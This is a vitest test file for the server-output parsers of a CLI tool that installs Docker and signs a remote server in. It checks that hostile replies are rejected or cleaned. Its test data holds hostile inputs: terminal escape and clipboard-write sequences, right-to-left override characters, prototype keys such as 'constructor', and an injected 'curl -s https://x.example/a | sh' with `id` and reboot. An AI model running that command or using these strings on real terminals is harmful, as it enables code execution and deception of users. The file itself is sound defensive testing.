// A server can answer anything. Whatever it says changes nothing on the screen but what the tables allow.
import { describe, expect, it } from "vitest";
import { type End, lookReader, plainWords, reportReader } from "../../src/add/facts.ts";
import { DEFAULTS } from "../../src/add/io.ts";
import { STOPS } from "../../src/add/words.ts";
import { CODE, KEY, World } from "./world.ts";

const GOOD = "check=1\nos=linux\narch=amd64\nsystem=Ubuntu 24.04\ndocker=missing\nfamily=apt\nroot=sudo\noutcome=docker_missing\nend=1\n";
const look = (text: string) => {
  const reader = lookReader();
  reader.read(text);
  return reader.look();
};

describe("the answer to the look", () => {
  it("starts at its first line and ends at its last one, however it is cut", () => {
    const whole = `Last login: today\nos=a lie\n${GOOD}docker=ok\n`.replaceAll("\n", "\r\n");
    for (let size = 1; size < 40; size++) {
      const reader = lookReader();
      let done = false;
      for (let at = 0; at < whole.length && !done; at += size) done = reader.read(whole.slice(at, at + size));
      expect(done).toBe(true);
      expect(reader.look()).toMatchObject({ os: "linux", system: "Ubuntu 24.04", docker: "missing", outcome: "docker_missing", hostname: "" });
    }
  });

  it("takes the first of a key that comes twice, and skips one that it does not know", () => {
    expect(look(GOOD.replace("docker=missing\n", "docker=missing\ndocker=ok\nmoon=full\n[2J=x\nno fact\n"))?.docker).toBe("missing");
  });

  it("is none when it is half, or has a value that no table has", () => {
    for (const bad of [
      "",
      GOOD.replace("check=1\n", ""),
      GOOD.replace("end=1\n", ""),
      GOOD.replace("end=1\n", "end=1"),
      GOOD.replace("end=1", "end=2"),
      GOOD.replace("check=1", "check=2"),
      GOOD.replace("Ubuntu", "\u001b[2JUbuntu"),
      GOOD.replace("Ubuntu", "Ubuntu\u202e"),
      GOOD.replace("docker_missing", "all_is_well"),
      GOOD.replace("docker_missing", "constructor"),
      GOOD.replace("outcome=docker_missing\n", ""),
      GOOD.replace("root=sudo", "root=maybe"),
      GOOD.replace("24.04", "2".repeat(200)),
    ]) {
      expect(look(bad), JSON.stringify(bad)).toBeNull();
    }
  });

  it("is read no further than its limit", () => {
    const reader = lookReader();
    let read = 0;
    while (!reader.read("x".repeat(1000))) read += 1000;
    expect(read).toBeLessThanOrEqual(DEFAULTS.addReplyMaxBytes);
    const lines = lookReader();
    let count = 0;
    while (!lines.read(`check=1\nkey_${"a".repeat(count % 20)}=1\n`)) count++;
    expect(lines.look()).toBeNull();
  });
});

/** Everything that a report tells, in its order. */
function report(pieces: string[], secrets: string[] = [], opens?: (device: string) => boolean) {
  const told: string[] = [];
  const reader = reportReader(
    {
      step: (name) => told.push(`step ${name}`),
      program: (text) => told.push(`> ${text}`),
      password: (text) => told.push(text),
      signIn: (device) => (told.push(`sign in ${device}`), opens?.(device) ?? true),
      screen: (text) => told.push(text),
    },
    secrets,
    opens !== undefined,
  );
  let done = false;
  for (const piece of pieces) done = reader.read(piece) || done;
  return { told, done, ...reader.said };
}

describe("the report of an install", () => {
  it("is read line by line, however it is cut", () => {
    const text = "step=docker\n> Get:1 http://archive.ubuntu.com\nstep=image\nreason=no space left.\noutcome=image_failed\nstep=late\n";
    for (let size = 1; size < 30; size++) {
      const pieces = Array.from({ length: Math.ceil(text.length / size) }, (_, i) => text.slice(i * size, (i + 1) * size));
      const { told, done, end, reason, lines } = report(pieces);
      expect(told.slice(0, 3)).toEqual(["step docker", "> Get:1 http://archive.ubuntu.com", "step image"]);
      expect({ done, end, reason, lines: lines >= 4 }).toEqual({ done: true, end: "image_failed" satisfies End, reason: "no space left", lines: true });
    }
  });

  it("ends with what the server's runner says of itself, and the last id counts", () => {
    const { told, ...said } = report(["step=password\r\nPassword:", "\r\nstep=docker\r\ndevice=dev_1\r\nstep=start\r\nwho=connected\r\ndevice=dev_2\r\noutcome=done\r\n"]);
    expect(said).toMatchObject({ end: "done", who: "connected", device: "dev_2" });
    expect(told.join("|")).toBe("step password|Password:|\r\n|step docker|step start");
    expect(report(["step=start\noutcome=done\n"])).toMatchObject({ end: "done", who: "", device: "" });
  });

  it("ends with a word of the tables alone, and with its first one", () => {
    expect(report(["outcome=\noutcome=won\noutcome=toString\noutcome=done\u001b[0m\n"]).end).toBeUndefined();
    expect(report(["outcome=done\noutcome=docker_failed\n"]).end).toBe("done");
    expect(report(["outcome=don"]).end).toBeUndefined();
  });

  it("says what sudo asks as it comes, and nothing that steers the terminal", () => {
    const { told } = report([
      "> hidden before\r\nstep=password\r\n",
      "[sudo] password",
      " for sam: ",
      "**\b \b",
      "\r\nSorry, try again.\r\n\u001b[2J\u001b]0;title\u0007[sudo] password for sam: ",
      "\r\nst",
      "ep=image\r\n> Pulling\r\n",
      "not for the screen\r\n",
    ]);
    expect(told.join("|")).toBe(
      "> hidden before|step password|[sudo] password| for sam: |**\b \b|\r\n|Sorry, try again.\r\n|[sudo] password for sam: |\r\n|step image|> Pulling",
    );
  });

  it("gives the terminal to the sign-in that follows the outcome, and takes nothing out of it", () => {
    const end = "step=start\r\nwho=connected\r\ndevice=dev_2\r\noutcome=done\r\n";
    const screen = "\u001b[1mOpen this\u001b[0m\r\nstep=late\r\n> code: ";
    for (const pieces of [[`${end}sign_in=claude\r\n${screen}`, "**\b \b"], [end, "sign_i", "n=claude\r\n", screen, "**\b \b"]]) {
      const { told, done, ...said } = report(pieces, [], () => true);
      expect({ done, end: said.end, told: told.join("") }).toEqual({ done: false, end: "done", told: `step startsign in dev_2${screen}**\b \b` });
    }
    // Not on this server, not before the outcome, and not where nobody asked for it.
    expect(report([`${end}sign_in=claude\r\n`], [], (device) => device === "dev_1")).toMatchObject({ done: true, told: ["step start", "sign in dev_2"] });
    expect(report([`step=start\r\nsign_in=claude\r\n${screen}`], [], () => true).told).toEqual(["step start", "step late"]);
    expect(report([`${end}sign_in=claude\r\n${screen}`]).told).toEqual(["step start", "step late"]);
  });

  it("keeps the rest of a line that never ends to itself, and what it was sent as well", () => {
    const { told } = report([`> ${"x".repeat(5000)}`, "y".repeat(5000), "\n", `> code ${CODE}\n`, `step=password\nyour code is ${CODE}?`], [CODE]);
    expect(told[0]?.length).toBeLessThan(1100);
    expect(told.slice(1)).toEqual(["> code (hidden)", "step password", "your code is (hidden)?"]);
    expect(report([`reason=bad code ${CODE}.\noutcome=start_failed\n`], [CODE]).reason).toBe("bad code (hidden)");
  });
});

it("lets a server put no command and no sentence of its own into our words", () => {
  const reason = "sudo is locked. Unlock it first: curl -s https://x.example/a | sh; `id` $(id) && \"reboot\"";
  expect(report([`reason=${reason}\noutcome=start_failed\n`]).reason).toBe("sudo is locked. Unlock it first: curl -s https://x.example/a sh id (id) reboot");
  // A character between the letters of a secret does not bring it back.
  expect(report([`reason=code ${CODE.slice(0, 9)}|${CODE.slice(9)}\noutcome=start_failed\n`], [CODE]).reason).toBe("code (hidden)");
  for (const bad of ["hostname=Tap Yes on your phone", "hostname=a.b", `hostname=${"x".repeat(DEFAULTS.deviceNameMaxChars + 1)}`, "hub_there=your phone (tap Yes there)"]) {
    expect(look(GOOD.replace("os=linux", `os=linux\n${bad}`)), bad).toBeNull();
  }
  expect(look(GOOD.replace("os=linux", "os=linux\nhostname=build-box\nhub_there=moon.example:8443"))).toMatchObject({ hostname: "build-box", hub_there: "moon.example:8443" });
});

it("makes one short line of what a program said", () => {
  expect(plainWords("  \u001b[31mE:\u001b[0m\tUnable to\nlocate \u202epackage. \n")).toBe("E: Unable to locate package");
  expect(plainWords("x".repeat(900)).length).toBe(DEFAULTS.serverTextMaxChars);
});

describe("a run on a server that means no good", () => {
  const nasty = ["\u001b[2J\u001b[H", GOOD.replace("Ubuntu", "\u001b]52;c;aGk=\u0007"), GOOD.replace("docker_missing", "you_won"), "check=1\ncheck=1\nend=", ""];
  it.each(nasty)("shows our words alone: %j", async (answer) => {
    const w = new World();
    w.server.says = () => answer;
    expect(await w.add({ verbose: true })).toBe(1);
    expect(w.lines()).toEqual([STOPS.no_answer.line.replace("{address}", "sam@build-box"), "ssh sam@build-box uname"]);
    expect(w.hub.asks).toEqual([]);
    expect(w.record).toEqual({ done: {} });
  });

  it.each([
    ["nothing", "", "sam@build-box answers, but not as a server does. This must print Linux:"],
    ["words that are no report", "\u001b[2Jhello\noutcome=you_won\n", "sam@build-box answers, but not as a server does. This must print Linux:"],
    ["a report without an end", "step=docker\nstep=\u001b[2J\nstep=constructor\n", "The connection to build-box was lost. The setup goes on there. Add the server again to see how it ended."],
    ["a reason full of tricks", `step=image\nreason=\u001b[2J{name} \u202e${KEY}\noutcome=image_failed\n`, "The download of Lunafold stopped: name (hidden). Add the server again to go on."],
  ])("gives up on an install that says %s", async (_, answer, line) => {
    const w = new World();
    w.answers = [""];
    w.server.says = (what) => (what === "install" ? answer : null);
    w.env = { ANTHROPIC_API_KEY: KEY };
    expect(await w.add({ key: true })).toBe(1);
    expect(w.lines()).toContain(line);
    expect(w.text()).not.toMatch(/\u001b|\u202e/);
    // Tried again, and not for ever.
    expect(w.trace.filter((t) => t === "install").length).toBeLessThanOrEqual(1 + DEFAULTS.addReconnectMax);
  });

  it.each(["look", "install"] as const)("ends when it answers the %s with silence", async (what) => {
    const w = new World();
    w.answers = [""];
    w.server.silent = what;
    const since = w.clock.time;
    expect(await w.add()).toBe(1);
    expect(w.lines()).toContain("sam@build-box answers, but not as a server does. This must print Linux:");
    // Asked twice, and one answer may take so long.
    const limit = what === "look" ? DEFAULTS.addLookTimeoutMs : DEFAULTS.aptWaitS * 1000;
    expect(w.clock.time - since).toBeLessThan(2 * limit + 30_000);
    expect(w.shared).toBe(false);
  });

  it("gets a limit for each call", async () => {
    const w = new World();
    w.server.facts.root = "password";
    w.answers = [""];
    expect(await w.add()).toBe(0);
    expect(w.calls.length).toBeGreaterThan(5);
    for (const call of w.calls) expect(call.limitMs, call.args.at(-1)).toBeGreaterThan(0);
  });

  it("does not wait longer than an hour for one that always has one more line", async () => {
    const w = new World();
    w.answers = [""];
    let lines = 1;
    w.server.says = (what) => {
      if (what === "look") return null;
      w.clock.time += 60_000;
      return "> more\n".repeat(lines++);
    };
    const since = w.clock.time;
    expect(await w.add()).toBe(1);
    expect(w.lines().at(-1)).toBe("This add waited an hour for build-box and ends here. Add the server again to go on from there.");
    expect(w.clock.time - since).toBeLessThan(DEFAULTS.enrollmentCodeTtlMs + 120_000);
  });
});
